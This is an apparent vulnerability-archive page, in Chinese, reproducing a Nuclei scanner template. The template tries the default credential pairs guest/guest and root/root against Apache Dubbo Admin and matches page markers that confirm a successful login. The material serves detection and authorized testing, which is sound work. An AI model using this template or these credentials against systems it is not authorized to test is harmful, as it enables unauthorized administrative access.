---
title: 'dubbo-admin-default-login: Apache Dubbo - Default Admin Discovery'
cve: ''
severity: 高危
type: ''
vendor: apache
product: Apache Dubbo
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/apache/dubbo-admin-default-login.yaml
biupoc_url: https://poc.biu.life/ti/GwggLKErQB5lqj7vvoZmblhxmASmFYrgjMe1qsGlICrnsqAJxp0NbOU_Ik9K6ZUN8jFn3YzvxS-UAlMbDc2EmZVG6eJziAyIq6vgMq7YleJz
references:
- https://docs.escape.tech/documentation/reference/vulnerabilities/dubbo_admin_default_login/
- https://dubbo.apache.org/en/overview/notices/admin/
- https://github.com/apache/dubbo/issues/1268
- https://dubbo-next.staged.apache.org/en/overview/notices/admin/
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/apache/dubbo-admin-default-login.yaml
- https://github.com/apache/dubbo-admin
---

# dubbo-admin-default-login: Apache Dubbo - Default Admin Discovery

> 数据来源：[BiuPoC](https://poc.biu.life/ti/GwggLKErQB5lqj7vvoZmblhxmASmFYrgjMe1qsGlICrnsqAJxp0NbOU_Ik9K6ZUN8jFn3YzvxS-UAlMbDc2EmZVG6eJziAyIq6vgMq7YleJz) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Apache Dubbo
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Apache Dubbo default admin credentials were discovered.

## PoC

```yaml
id: dubbo-admin-default-login

info:
  name: Apache Dubbo - Default Admin Discovery
  author: ritikchaddha
  severity: high
  description: Apache Dubbo default admin credentials were discovered.
  reference:
    - https://www.cnblogs.com/wishwzp/p/9438658.html
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:L
    cvss-score: 8.3
    cwe-id: CWE-522
  metadata:
    max-request: 2
  tags: dubbo,apache,default-login,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/"
    headers:
      Content-Type: application/x-www-form-urlencoded
      Authorization: "Basic {{base64(username + ':' + password)}}"

    attack: pitchfork
    payloads:
      username:
        - guest
        - root
      password:
        - guest
        - root

    matchers-condition: and
    matchers:
      - type: word
        words:
          - "<title>Dubbo Admin</title>"
          - "/sysinfo/versions"
          - "{{username}}', '/logout')"
        condition: and

      - type: status
        status:
          - 200
# digest: 4b0a00483046022100ff892255714e5d2579b8b62fbe049abfec44581027363a488305ed46c8b19da9022100ed1633f8edf2db21a8bb0699fd8532b4522d5bd4e1764222e73c68bf248859ef:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_dubbo-admin-default-login-apache-dubbo-default-admin-discovery.yaml`](../../pocs/2025/2025_dubbo-admin-default-login-apache-dubbo-default-admin-discovery.yaml)


## 参考链接

- https://docs.escape.tech/documentation/reference/vulnerabilities/dubbo_admin_default_login/
- https://dubbo.apache.org/en/overview/notices/admin/
- https://github.com/apache/dubbo/issues/1268
- https://dubbo-next.staged.apache.org/en/overview/notices/admin/
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/apache/dubbo-admin-default-login.yaml
- https://github.com/apache/dubbo-admin
